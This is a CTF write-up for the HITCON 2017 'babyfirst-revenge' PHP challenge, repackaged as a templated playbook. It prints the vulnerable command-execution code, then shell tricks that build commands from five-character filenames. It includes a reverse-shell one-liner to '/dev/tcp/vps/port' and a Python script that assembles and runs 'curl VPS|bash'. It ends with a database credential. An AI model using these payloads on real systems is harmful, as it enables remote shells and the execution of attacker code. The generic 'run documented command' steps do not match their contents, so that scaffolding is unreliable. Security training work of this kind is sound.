# 2017 Baby First Revenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F52E65AA1D607675`
> Repository: shimmeris/CTF-Web-Challenges
> Original path: RCE/hitcon-2017-babyfirst-revenge/writeup/README.md
> Source: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/RCE/hitcon-2017-babyfirst-revenge/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Web Challenges
**Difficulty:** 

## Description

[HITCON 2017 babyfirst-revenge[-v2]浅析](https://xz.aliyun.com/t/1579)

## Concept

[HITCON 2017 babyfirst-revenge[-v2]浅析](https://xz.aliyun.com/t/1579)

## Objective

Reproduce the documented solution for 2017 Baby First Revenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```php
<?php
    $sandbox = '/www/sandbox/' . md5("orange" . $_SERVER['REMOTE_ADDR']);
    @mkdir($sandbox);
    @chdir($sandbox);
    if (isset($_GET['cmd']) && strlen($_GET['cmd']) <= 5) {
        @exec($_GET['cmd']);
    } else if (isset($_GET['reset'])) {
        @exec('/bin/rm -rf ' . $sandbox);
    }
    highlight_file(__FILE__);
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
>-t\
>\>g
>l\
>s\ \
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
ls>c
ls>>c

cat a
-t\
>g
a   # 以上无效命令
l\
s \
-t\
>g
a   # 以下无效命令
l\
s \
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
bash -i >& /dev/tcp/vps/port 0>&1
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
import requests
from time import sleep
from urllib import quote

payload = [
    # generate `ls -t>g` file `_`
    '>ls\\',
    'ls>_',
    '>\ \\',
    '>-t\\',
    '>\>g',
    'ls>>_',

    # generate `curl VPS|bash`
    # * 为隐去的 VPS ip 地址十进制的某位
    '>sh\ ',
    '>ba\\',
    '>\|\\',
    '>2\\',
    '>1*\\',
    '>8*\\',
    '>5*\\',
    '>7*\\',
    '>\ \\',
    '>rl\\',
    '>cu\\',

    # exec
    'sh _', 
    'sh g', 
]

r = requests.get('http://127.0.0.1:8008/?reset=1')
for i in payload:
    assert len(i) <= 5 
    r = requests.get('http://127.0.0.1:8008/?cmd=' + quote(i))
    print(i)
    sleep(0.2)
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** Flag is in the MySQL database
fl4444g / SugZXUtgeJ52_Bvr

## Source

- Repository: `shimmeris/CTF-Web-Challenges`
- Path: `RCE/hitcon-2017-babyfirst-revenge/writeup/README.md`
- Commit: `ba741a2d18bd624b420e3b69874eed337578f91f`
- URL: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/RCE/hitcon-2017-babyfirst-revenge/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
